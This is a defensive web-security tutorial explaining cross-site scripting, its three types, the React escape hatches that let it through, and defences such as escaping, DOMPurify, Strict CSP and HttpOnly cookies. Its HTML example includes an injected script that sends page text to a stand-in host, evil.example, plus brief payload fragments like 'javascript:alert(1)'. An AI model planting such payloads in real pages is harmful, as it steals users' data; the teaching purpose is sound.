---
title: "XSS from first principles: how untrusted strings become executable code"
date: 2026-12-31
summary: Why browsers cannot tell your code from an attacker's string, the three types of XSS, and the everyday patterns that still sneak past React.
series: web-security
order: 201
part: Browser and frontend
draft: false
---

**What you'll learn:** what XSS actually is, why modern sites ship dozens of `<script>` tags in the first place, the three common escape hatches that bypass React's escaping, and how CSP acts as the safety net.

**Cross-site scripting (XSS)** happens when untrusted data is interpreted by the browser as executable JavaScript inside your site's origin. Once it runs, it has the exact same permissions as your own frontend code: it can read the DOM, click buttons, submit forms, and call your API as the logged-in user.

## Why a normal page already carries so many `<script>` tags

If you view source on a modern React or Next.js page, you will see many `<script>` tags even if you never wrote one yourself. Three different actors put scripts into HTML:

1. **Your framework (the majority):** Next.js injects external JS bundles to hydrate React on the client (turning static HTML into interactive buttons and state) plus inline scripts like `self.__next_f.push([...])` to pass server-rendered data to the browser.
2. **Your own integrations:** analytics beacons, sign-in SDKs, or `<script type="application/ld+json">` structured data.
3. **An attacker (when an XSS bug exists):** an injected `<script>` tag mixed straight into the HTML document.

The server sends all of them in the same HTTP response, and the browser executes them in the user's tab with the same origin privileges.

```html
<!-- 1. Framework bundle -->
<script src="/_next/static/chunks/main-app-d4e5f6.js" async></script>
<!-- 2. Framework inline hydration data -->
<script>self.__next_f.push([1, "...page data..."])</script>
<!-- 3. Attacker payload if a field is not escaped -->
<script>fetch("https://evil.example/steal?html=" + encodeURIComponent(document.body.innerText))</script>
```

## The three ways XSS happens

- **Stored XSS:** the attacker saves a payload in your database (a brand name, comment, or profile bio). Every user who views that record runs the script.
- **Reflected XSS:** the payload rides in a URL query parameter or form input and gets echoed back in the HTML response.
- **DOM-based XSS:** the server HTML is clean, but client-side JavaScript reads something untrusted (like `location.search`) and passes it into `innerHTML`, `eval()`, or `javascript:` URLs.

## Where XSS still sneaks past React

React automatically escapes plain text nodes like `<p>{userInput}</p>`, turning `<` into `&lt;`. XSS usually enters through explicit escape hatches:

1. **`dangerouslySetInnerHTML`** with unsanitized HTML, markdown, or inline SVG.
2. **JSON-LD `<script type="application/ld+json">`** where a string contains `</script><script>...`. Always escape `<` as `\u003c` before serializing JSON into a `<script>` tag.
3. **Untrusted `href` / `src` attributes** holding `javascript:alert(1)` — validate URLs to allow only `https:`, `http:`, or relative paths.

## Defence in depth for XSS

- **Primary fix (Prevent):** escape on output, avoid raw HTML, validate URL schemes, and sanitize rich text with a strict allowlist (such as DOMPurify) if you truly need it.
- **Second layer (Block):** enforce a [Strict CSP](/blog/strict-csp-vs-allowlists) so injected scripts fail to run even if an escaping bug slips into production.
- **Third layer (Contain):** store session tokens in [`HttpOnly` cookies](/blog/cookies-tokens-and-bff) so a rogue script cannot steal the raw token for offline reuse.

> [!PRINCIPLE] Core principle
> Data is never code. Escape at every rendering boundary, watch framework escape hatches closely, and treat Strict CSP and `HttpOnly` cookies as the backstops when escaping fails.
